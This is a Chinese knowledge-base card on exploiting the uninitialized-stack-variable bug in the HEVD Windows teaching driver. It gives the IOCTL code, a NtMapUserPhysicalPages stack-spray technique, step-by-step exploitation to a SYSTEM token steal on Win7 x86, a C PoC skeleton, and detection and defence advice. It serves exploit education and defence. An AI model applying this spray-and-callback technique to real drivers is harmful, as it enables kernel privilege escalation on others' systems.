---
id: binary-pwn-kernel-hevd-uninitialized-stack-var-ntmapuserphysicalpages-stack-spray-lpe
title: Windows 内核未初始化栈变量（HEVD TriggerUninitializedStackVariable）：NtMapUserPhysicalPages 栈喷射铺满内核栈，让未初始化 Callback 取到用户态 shellcode 地址提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: hevd-uninitialized-stack-variable-ntmapuserphysicalpages-stack-spray
tags:
- pwn
- kernel
- windows
- hevd
- uninitialized-stack
- stack-spray
- ntmapuserphysicalpages
- function-pointer
- callback-hijack
- token-steal
- ioctl
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:17:36+08:00'
  notes: 已对照原文核对：HEVD TriggerUninitializedStackVariable 未初始化栈变量 + NtMapUserPhysicalPages 栈喷射写法、IOCTL 0x22202f、windbg 输出与 PoC 骨架均与原文一致；原文未标注受影响版本；演示环境为 Win7 x86 SP1 教学驱动，原文 gif 仅见桌面未见提权输出。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hevd-uninitialized-stack-var-ntmapuserphysicalpages-stack-spray-lpe/
draft: false
kb_aliases:
- HEVD Uninitialized Stack Variable
- 未初始化栈变量
- TriggerUninitializedStackVariable
- NtMapUserPhysicalPages 栈喷射
- 内核栈喷射 stack spray
- 未初始化栈变量 Callback 劫持
- uninitialized stack variable kernel exploit
---

## 一句话结论

驱动 `TriggerUninitializedStackVariable` 把栈上结构体 `_UNINITIALIZED_STACK_VARIABLE`（含 `Value`、`Callback` 两个字段）只在输入魔数 `0xBAD0B0B0` 时初始化，否则两个字段保留内核栈残留数据，随后仍执行 `if (Callback) Callback()`；攻击者先用 `NtMapUserPhysicalPages` 在**同一线程**把内核栈铺满用户态 shellcode 地址（栈喷射），再发魔数不匹配的 IOCTL，未初始化 `Callback` 取到喷射值而被间接调用，Win7 x86（未启用 SMEP）下 ring0 直接执行用户态 shellcode 做 token 窃取提权为 SYSTEM。

## 原理

- **漏洞点**：`TriggerUninitializedStackVariable(void *UserBuffer)` 中局部变量 `_UNINITIALIZED_STACK_VARIABLE UninitializedStackVariable`（约 [ebp-10Ch]，x86 下字段 `Value` 在 +0、`Callback` 在 +4）只有在 `UserValue = *(_DWORD *)UserBuffer == 0xBAD0B0B0` 时才被赋值 `Value = 0xBAD0B0B0; Callback = UninitializedStackVariableObjectCallback;`；输入任何其他值时不初始化，随后仍执行 `if (UninitializedStackVariable.Callback) UninitializedStackVariable.Callback();`——即用栈残留值做间接调用（`.text: call dword ptr [ebp-108h]`，`cmp dword ptr [ebp-108h], edi` 判断非 0）。函数有 SEH 框架（CPPEH_RECORD，`__try/__except`），异常会被捕获不至于直接蓝屏。
- **栈残留即攻击面**：内核栈按线程复用、函数返回后不清零；未喷射时实测 `Value=0x00000002`、`Callback=0x00000000`（栈残留），`if` 不成立直接返回——所以要利用必须先把同线程内核栈的这段区域写满可控值。
- **为什么用 NtMapUserPhysicalPages 栈喷射**：`NtMapUserPhysicalPages(VirtualAddress, NumberOfPages, UserPfnArray)` 声明了栈上局部数组 `ULONG_PTR StackArray[COPY_STACK_SIZE]`，`COPY_STACK_SIZE = 1024`；x86 下 1024×4 = 4096 字节恰好一页。传入 `NumberOfPages = 0x400`（1024）和攻击者构造的 `UserPfnArray` 时，内核把用户数组逐项拷到该栈数组里——即攻击者的 1024 个 DWORD 被写到该线程当前内核栈的这段 4KB 区域。系统调用返回后数据留在栈上；紧接着同线程进 `DeviceIoControl`，`TriggerUninitializedStackVariable` 的栈帧复用同一块内存，`UninitializedStackVariable.Value`/`Callback` 恰好落在被喷区域，读出攻击者填的 0x00931040 这类地址。
- **为什么能直接执行**：Win7 x86 SP1 未启用 SMEP（32 位内核也不支持该特性），ring0 可以直接执行用户态虚拟地址上的 shellcode，不需要 ROP / 关 CR4。shellcode 从 `fs:[0x124]` 取 KTHREAD→EPROCESS，遍历 ActiveProcessLinks 用 System（PID 4）的 token 替换当前进程 token 后返回；`DeviceIoControl` 正常返回，随后用户态起 cmd 即为 SYSTEM。
- **控制码**：`#define HEVD_IOCTL_UNINITIALIZED_MEMORY_STACK IOCTL(0x80B)` → `(0x22 << 16) | (0 << 14) | (0x80b << 2) | 3 = 0x22202f`（FILE_DEVICE_UNKNOWN=0x22，METHOD_NEITHER=3，FILE_ANY_ACCESS=0）。
- **喷射-触发必须紧邻且同线程**：内核栈残留依赖线程复用，若中间插入其它 syscall 或跨线程调度，栈上 4KB 区域可能被覆盖/换栈，命中率下降。

## 触发条件

- 存在「按输入条件初始化栈上结构体、其它分支仍对未初始化函数指针做判空后调用」的驱动缺陷。
- 能通过带栈上用户可写数组的 syscall（如 `NtMapUserPhysicalPages` 的 `StackArray[1024]`）或其它途径把攻击者值摆到同线程内核栈残留区。
- 内核允许执行用户态地址（SMEP 未启用，如 32 位 Win7）；否则需把回调改为内核 gadget/内核 shellcode 并做 ROP。
- 非特权用户可 `CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver")` 并对该控制码发 `DeviceIoControl`；喷射与触发在同一线程内先后执行。

## 利用步骤

1. `CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver", GENERIC_READ|GENERIC_WRITE, NULL, NULL, OPEN_EXISTING, NULL, NULL)` 取得设备句柄。
2. 先传 `0xBAD0B0B0` 调一次 `DeviceIoControl(hDevice, 0x22202f, buf, 4, ...)`：驱动走正规分支（调试输出 `Value: 0xBAD0B0B0`、`Callback: 0x8D6A3EE8`、`[+] Uninitialized Stack Variable Object Callback`），确认通道。
3. 传 `0xBAD0B0B1`：`Value=0x00000002`、`Callback=0x00000000`，`if (Callback)` 不成立、直接返回——确认未初始化状态。
4. 构造栈喷射缓冲：`malloc(1024 * 4)`，把每个 DWORD 都写成 `(DWORD)&ShellCode`（用户态 shellcode 地址）。
5. 调 `NtMapUserPhysicalPages(NULL, 0x400, StackSpray)`：内核把 1024 个 DWORD 拷到栈上 `StackArray[1024]`，返回后整页残留 shellcode 地址。
6. 立即同线程调 `DeviceIoControl(hDevice, 0x22202f, buf, 4, ...)`（`buf` 首 DWORD = `0xBAD0B0B1`）：未初始化 `Callback` = `0x00931040`（shellcode 地址）→ 非 0 → `call dword ptr [ebp-108h]` 执行。
7. shellcode 完成 token 窃取，返回后用户态起 cmd 提权为 SYSTEM。windbg 断在 `HEVD!TriggerUninitializedStackVariable+0x8c` 时 `dd 0x92E2F9C8` 可见 `Value`/`Callback` 及后续栈区全是 `0x00931040`，`u 0x00931040` 为 shellcode（`push ebx; push esi; push edi; pushad; mov eax, fs:[0x124]...`）。

## PoC

```c
// 触发代码（原文骨架，Win7 x86）
VOID Trigger_shellcode()
{
    DWORD bReturn = 0;
    char buf[4] = { 0 };
    *(PDWORD32)(buf) = 0xBAD0B0B0 + 1;   // 不匹配魔数 → Callback 保持未初始化

    DeviceIoControl(hDevice, 0x22202f, buf, 4, NULL, 0, &bReturn, NULL);
}
```

```c
// 栈喷射：1024 个 DWORD 全填 shellcode 地址，经 NtMapUserPhysicalPages 的栈上 StackArray[1024] 留下
PDWORD StackSpray = (PDWORD)malloc(1024 * 4);
memset(StackSpray, 0x41, 1024 * 4);
for (int i = 0; i < 1024; i++)
    *(PDWORD)(StackSpray + i) = (DWORD)&ShellCode;

NtMapUserPhysicalPages(NULL, 0x400, StackSpray);
Trigger_shellcode();
```

说明：`NtMapUserPhysicalPages` 未在 `winternl.h` 导出时需自行 `GetProcAddress(ntdll, "NtMapUserPhysicalPages")`（或声明为 `NTSTATUS __stdcall`）；喷射调用与 `Trigger_shellcode()` 必须是同一线程且紧邻执行。shellcode 为 Win7 x86 token 窃取 stub。

## 变体与关联

- 同 HEVD 未初始化函数指针的**堆**版本：[[binary-pwn-kernel-hevd-uninitialized-paged-pool-heap-callback-lpname-spray]]（`TriggerUninitializedHeapVariable`，分页池 0xF0 块用 CreateEventW lpName 池喷射）；本卡是**栈**版本，靠栈喷射而非池风水，且不需要驱动自身提供栈写入接口。
- 跨平台同类：[[binary-pwn-kernel-uninitialized-stack-var-fn-pointer-cr4-smep-bypass]]（Linux 教学驱动未初始化栈变量 `stack_obj.fn`，用驱动自己的 copy_from_user 4096 字节摆栈、native_write_cr4 关 SMEP、commit_creds 提权）——相同点是"未初始化栈上函数指针被栈残留控制"；差异点是平台（Windows/无 SMEP 直接用户态 shellcode vs Linux/SMEP 需关 CR4 + commit_creds），且本卡的通用栈喷射原语 `NtMapUserPhysicalPages` 不依赖驱动自带栈写入接口。
- 同系列 HEVD：[[binary-pwn-kernel-hevd-win7-x86-stack-overflow-ret2usr-token-steal]]（栈溢出 ret2usr）、[[binary-pwn-kernel-hevd-arbitrary-write-what-where-token-steal]]、[[binary-pwn-kernel-hevd-nonpaged-pool-uaf-fake-object-callback]]。
- 提权 shellcode 通用写法：[[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]]。
- 变体：SMEP 开启的平台（Win8+/x64）不能直接调用户态 shellcode，可用内核 ROP 关 CR4 或把回调指向内核 gadget；也可用其它带栈上数组的 syscall 做栈喷射。
- 边界：栈残留受线程/调度影响（喷射与触发须同线程紧邻）；`Callback` 残留为 0 时 `if` 不成立不触发；原文环境为 Win7 x86 SP1 + HEVD 教学驱动，属原理演示，真实目标需找同类未初始化栈变量缺陷。

## 检测与防御

- 检测：驱动中出现「条件分支才初始化栈上结构体、随后 `if (ptr) ptr()` 调用」模式；短时间内同一线程大量调用 `NtMapUserPhysicalPages` 且 `UserPfnArray` 内容异常（正常是 PFN 序号，攻击样本是重复的用户态地址）；内核 RIP/Call Trace 落在用户态地址（无 SMEP 环境）；`\\\\.\\HackSysExtremeVulnerableDriver` 等测试驱动被非特权进程打开。
- 防御：栈上结构体定义处初始化/`memset` 清零，函数入口清零栈变量或编译启用自动变量零初始化（`/d2zeroInitStack` 或等价选项）；调用前校验函数指针非空且落在合法内核地址范围；启用 SMEP/SMAP（Win8+ x64）；限制驱动设备对象 ACL，IOCTL 需管理员权限；不加载 HEVD 等教学驱动；开启 Driver Verifier。
